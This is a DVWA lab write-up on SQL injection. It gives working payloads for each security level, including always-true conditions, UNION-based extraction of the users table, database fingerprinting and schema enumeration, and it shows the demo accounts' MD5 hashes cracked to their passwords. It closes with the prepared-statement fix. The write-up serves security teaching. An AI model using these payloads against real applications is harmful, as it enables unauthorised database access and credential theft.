# SQL Injection (DVWA Writeup)

| | |
|---|---|
| **Vulnerability** | SQL Injection |
| **OWASP** | A03:2021 – Injection |
| **Levels** | Low, Medium, High, and the Impossible fix |
| **Tools** | A web browser, or `curl` |
| **You will learn** | How your input becomes part of a database query, and how to read hidden data |

## The idea

DVWA has a box where you type a user ID, and it shows you that user's name. Behind the box, the app builds a sentence for its database that looks like this:

```sql
SELECT first_name, last_name FROM users WHERE user_id = '1'
```

Your input goes **inside the two single quotes**. If the app drops your text in without cleaning it, you can send a quote of your own, close the string early, and then write your own database logic. That is SQL injection.

Log in to DVWA as `admin` / `password`. For each part below, open **DVWA Security**, set the level, press **Submit**, then type the payload into the **User ID** box on the SQL Injection page.

## Low

Here is the whole query the Low page builds (from DVWA's own source):

```php
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
```

Your `$id` is pasted straight in. Nothing checks it.

**Step 1 — prove the bug.** Type a single quote `'` in the box. Depending on the server's settings you either get a database error or the result simply vanishes (on this Kali build, error display is off, so the page just stops showing a user). Either way your quote reached the query and broke it — that is the whole vulnerability in one character.

**Step 2 — make it always true.** Type:

```
' OR '1'='1
```

The query becomes `... WHERE user_id = '' OR '1'='1'`. The part `OR '1'='1'` is always true, so the database stops filtering by ID and returns **every** user.

**Step 3 — read the password hashes.** The real prize is the data in the `users` table. We use `UNION` to add our own rows to the result:

```
1' UNION SELECT user, password FROM users-- -
```

Real output:

```
First name: admin     Surname: 5f4dcc3b5aa765d61d8327deb882cf99
First name: gordonb   Surname: e99a18c428cb38d5f260853678922e03
First name: 1337      Surname: 8d3533d75ae2c3966d7e0d4fcc69216b
First name: pablo     Surname: 0d107d09f5bbe40cade3de5c71e9e9b7
First name: smithy    Surname: 5f4dcc3b5aa765d61d8327deb882cf99
```

Two things make `UNION` work here: our `SELECT` returns **two** columns, the same number the page shows (first name, surname), and `-- -` comments out the rest of the original query so it doesn't get in the way.

Those are MD5 password hashes. DVWA ships with the same five demo accounts on every install, so these are not secret — they crack to the well-known defaults:

| User | Hash | Password |
|---|---|---|
| admin | `5f4dcc3b5aa765d61d8327deb882cf99` | password |
| gordonb | `e99a18c428cb38d5f260853678922e03` | abc123 |
| 1337 | `8d3533d75ae2c3966d7e0d4fcc69216b` | charley |
| pablo | `0d107d09f5bbe40cade3de5c71e9e9b7` | letmein |
| smithy | `5f4dcc3b5aa765d61d8327deb882cf99` | password |

**Step 4 — fingerprint the database.** You can read almost anything. For example, the database version and the account the app connects as:

```
1' UNION SELECT version(), current_user()-- -
```

```
First name: 11.8.9-MariaDB-4 from Debian   Surname: dvwa@localhost
```

## Medium

Medium stops putting quotes around your input, and it runs your text through `mysqli_real_escape_string`, which escapes quotes:

```php
$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id);
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```

Look closely: there are now **no quotes** around `$id`. Escaping quotes does nothing, because we don't need any. The ID box is also a dropdown, but that only limits the browser — we send our own value with the request (use the browser's developer tools, or `curl`).

Send this as the `id` value:

```
1 UNION SELECT user, password FROM users-- -
```

Real output — the same five hashes come out:

```
First name: admin     Surname: 5f4dcc3b5aa765d61d8327deb882cf99
First name: gordonb   Surname: e99a18c428cb38d5f260853678922e03
First name: 1337      Surname: 8d3533d75ae2c3966d7e0d4fcc69216b
First name: pablo     Surname: 0d107d09f5bbe40cade3de5c71e9e9b7
First name: smithy    Surname: 5f4dcc3b5aa765d61d8327deb882cf99
```

Lesson: escaping quotes is not a fix. A number dropped into a query without quotes is just as dangerous.

## High

High keeps the quotes and adds `LIMIT 1`, so only one row should come back. It also reads the ID from a **different page** (a small pop-up), which is meant to slow automatic tools down:

```php
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
```

The quotes are back, so we close them, and we comment out the `LIMIT 1` so it can't cut our rows short:

```
' UNION SELECT user, password FROM users-- -
```

Real output — all five rows come back, the `LIMIT 1` is gone:

```
First name: admin     Surname: 5f4dcc3b5aa765d61d8327deb882cf99
First name: gordonb   Surname: e99a18c428cb38d5f260853678922e03
First name: 1337      Surname: 8d3533d75ae2c3966d7e0d4fcc69216b
First name: pablo     Surname: 0d107d09f5bbe40cade3de5c71e9e9b7
First name: smithy    Surname: 5f4dcc3b5aa765d61d8327deb882cf99
```

## The fix — Impossible

The Impossible page shows how it should be done:

```php
if( is_numeric( $id ) ) {
    $id = intval( $id );
    $data = $db->prepare( 'SELECT first_name, last_name FROM users WHERE user_id = (:id) LIMIT 1;' );
    $data->bindParam( ':id', $id, PDO::PARAM_INT );
    $data->execute();
}
```

Three real defences:

1. **A prepared statement.** The query and the data travel separately. The database always treats `:id` as a value, never as part of the command, so a quote in your input stays just a quote.
2. **`is_numeric` and `intval`.** The ID has to be a number, and it is forced to an integer.
3. **An anti-CSRF token**, so the request must come from the real form.

The prepared statement alone stops the injection. The rest is defence in depth.

## Common mistakes

- **Forgetting the comment.** Without `-- -` (or `#`), the leftover `'` from the original query breaks your own query. Note the space after `-- `.
- **The wrong number of columns.** `UNION` needs the same number of columns as the page shows. Here it is two. Send `' UNION SELECT 1,2-- -` first to check.
- **Trying to escape quotes at Medium.** There are no quotes there — send a plain number followed by `UNION`.

## Practice

List the tables in the database, then find the one with the passwords:

```
1' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema=database()-- -
```

Which table holds the login data, and which column holds the hashes?

---

[← Insecure CAPTCHA](../insecure-captcha/README.md) | [All DVWA writeups](../README.md) | [SQL Injection (Blind) →](../sql-injection-blind/README.md)
